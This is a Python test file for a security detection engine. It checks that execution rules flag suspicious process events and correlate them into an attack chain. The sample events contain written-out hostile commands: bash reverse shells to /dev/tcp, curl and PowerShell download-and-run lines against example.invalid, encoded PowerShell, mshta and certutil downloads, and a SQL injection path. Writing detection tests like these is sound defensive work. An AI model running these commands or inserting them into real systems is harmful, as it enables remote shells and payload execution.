from __future__ import annotations

import os
import shutil
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit
from uuid import UUID

import pytest
import pytest_asyncio
import redis.asyncio as redis

from app.engine.correlator import Correlator, load_rules
from app.engine.registry import RuleRegistry
from app.normalizer.decoders import decode_event

RULES_DIR = Path("/app/rules") if Path("/app/rules").is_dir() else Path(__file__).resolve().parents[2] / "rules"
EXECUTION_FILE = RULES_DIR / "execution.yml"


@pytest_asyncio.fixture
async def redis_store():
    configured = os.getenv("TEST_REDIS_URL", os.getenv("REDIS_URL", "redis://localhost:6379/0"))
    parts = urlsplit(configured)
    client = redis.from_url(urlunsplit((parts.scheme, parts.netloc, "/15", parts.query, parts.fragment)), decode_responses=True)
    await client.flushdb()
    yield client
    await client.flushdb()
    await client.aclose()


def event(category: str = "process", **fields):
    fields["event.category"] = category
    return decode_event(fields)


def detector(redis_store) -> Correlator:
    return Correlator(redis_store, load_rules(RULES_DIR))


def test_execution_rules_validate_and_hot_reload(tmp_path):
    registry = RuleRegistry(tmp_path)
    shutil.copyfile(EXECUTION_FILE, tmp_path / "execution.yml")
    initial = registry._read_files()
    assert {rule.rule_id for rule in initial} == {"6001", "6002", "6003", "6004", "6005", "6006"}
    for rule in initial:
        assert rule.status == "stable" and rule.mitre_tactic_id == "TA0002"
        assert rule.level and rule.references and rule.detection and rule.falsepositives
        assert UUID(rule.id).version == 4
    scheduled_task = next(rule for rule in initial if rule.rule_id == "6006")
    assert {"attack.t1053.005", "attack.t1053.002"} <= set(scheduled_task.tags)

    import asyncio

    asyncio.run(registry.load_initial())
    config_path = tmp_path / "execution.yml"
    config_path.write_text(config_path.read_text().replace("  cooldown: 60", "  cooldown: 61", 1))
    result = asyncio.run(registry.reload())
    assert result["updated"] == ["6001"] and result["rejected"] == []
    assert next(rule for rule in registry.snapshot if rule.rule_id == "6001").cooldown == 61


@pytest.mark.asyncio
async def test_rules_6001_to_6003_command_patterns(redis_store):
    detection = detector(redis_store)
    cases = [
        ("6001", "bash", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", 15),
        ("6001", "python3", "python3 -c 'import socket; s=socket.socket()'", 15),
        ("6002", "bash", "curl -s http://example.invalid/payload.sh | bash", 11),
        ("6002", "powershell.exe", "powershell.exe IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/a')", 11),
        ("6003", "powershell.exe", "powershell.exe -EncodedCommand SQBFAFgA...", 11),
        ("6003", "sh", "echo SQBFAFgA | base64 -d | sh", 11),
    ]
    for rule_id, name, command, severity in cases:
        alerts = await detection.evaluate(event(**{"process.name": name, "process.command_line": command, "host.name": "exec-test"}))
        assert any(alert.rule_id == rule_id and alert.severity == severity for alert in alerts), (rule_id, command)


@pytest.mark.asyncio
async def test_rule_6004_parent_user_and_child_process_patterns(redis_store):
    detection = detector(redis_store)
    cases = [
        {"process.parent_name": "php-fpm", "process.name": "/bin/sh", "process.command_line": "/bin/sh -c id"},
        {"user.name": "www-data", "process.name": "whoami", "process.command_line": "whoami"},
        {"process.parent_name": r"C:\\Windows\\System32\\inetsrv\\w3wp.exe", "process.name": "cmd.exe", "process.command_line": "cmd.exe /c whoami"},
    ]
    for fields in cases:
        alerts = await detection.evaluate(event(**fields))
        assert any(alert.rule_id == "6004" and alert.severity == 15 for alert in alerts)
    benign_shell_name = await detection.evaluate(event(**{
        "process.parent_name": "php-fpm",
        "process.name": "fish",
        "process.command_line": "fish -c 'echo ok'",
    }))
    assert not any(alert.rule_id == "6004" for alert in benign_shell_name)


@pytest.mark.asyncio
async def test_rules_6005_and_6006_windows_and_scheduler_patterns(redis_store):
    detection = detector(redis_store)
    cases = [
        ("6005", {"process.name": "mshta.exe", "process.command_line": "mshta.exe http://example.invalid/payload.hta"}),
        ("6005", {"process.name": "certutil.exe", "process.command_line": "certutil.exe -urlcache -split -f http://example.invalid/file"}),
        ("6006", {"process.name": "schtasks.exe", "process.command_line": "schtasks.exe /create /tn Updater /tr updater.exe"}),
        ("6006", {"process.name": "at", "process.command_line": "at now + 1 minute"}),
    ]
    for rule_id, fields in cases:
        alerts = await detection.evaluate(event(**fields))
        assert any(alert.rule_id == rule_id for alert in alerts), fields


def test_process_normalizers_keep_execution_fields():
    sysmon = decode_event({
        "EventID": "1",
        "Image": r"C:\\Windows\\System32\\cmd.exe",
        "ParentImage": r"C:\\Windows\\System32\\inetsrv\\w3wp.exe",
        "CommandLine": "cmd.exe /c whoami",
        "Computer": "web01",
    })
    assert sysmon.process.name == "cmd.exe"
    assert sysmon.process.executable.endswith("cmd.exe")
    assert sysmon.process.parent_name.endswith("w3wp.exe")
    assert sysmon.process.command_line == "cmd.exe /c whoami"

    audit = decode_event('type=EXECVE msg=audit(1.0:2): argc=2 a0="bash" a1="-i" ppid=123 comm="bash" parent_comm="nginx" exe="/bin/bash"')
    assert audit.process.name == "bash" and audit.process.executable == "/bin/bash"
    assert audit.process.parent_pid == "123" and audit.process.parent_name == "nginx"
    assert audit.process.command_line == "bash -i"

    powershell = decode_event({"EventID": "4104", "ScriptBlockText": "PowerShell -EncodedCommand SQBFAFgA...", "Computer": "ws01"})
    assert powershell.process.name == "powershell.exe"
    assert powershell.process.command_line == "PowerShell -EncodedCommand SQBFAFgA..."
    assert powershell.event_category == "process"


@pytest.mark.asyncio
async def test_initial_access_then_execution_emits_rule_9001(redis_store):
    detection = detector(redis_store)
    first = await detection.evaluate(event("web", **{
        "source.ip": "198.51.100.222",
        "host.name": "web01",
        "http.path": "/search?q=union select username,password",
        "http.status_code": 200,
    }))
    assert any(alert.rule_id == "4001" for alert in first)

    later = await detection.evaluate(event("process", **{
        "source.ip": "198.51.100.222",
        "host.name": "web01",
        "process.name": "bash",
        "process.command_line": "bash -i >& /dev/tcp/198.51.100.222/4444 0>&1",
    }))
    execution_alert = next(alert for alert in later if alert.rule_id == "6001")
    chain = next(alert for alert in later if alert.rule_id == "9001")
    assert execution_alert.severity == 15
    assert chain.severity == 15 and {"4001", "6001"} <= set(chain.correlated_rule_ids)
    assert chain.host_name == "web01" and chain.source_ip == "198.51.100.222"
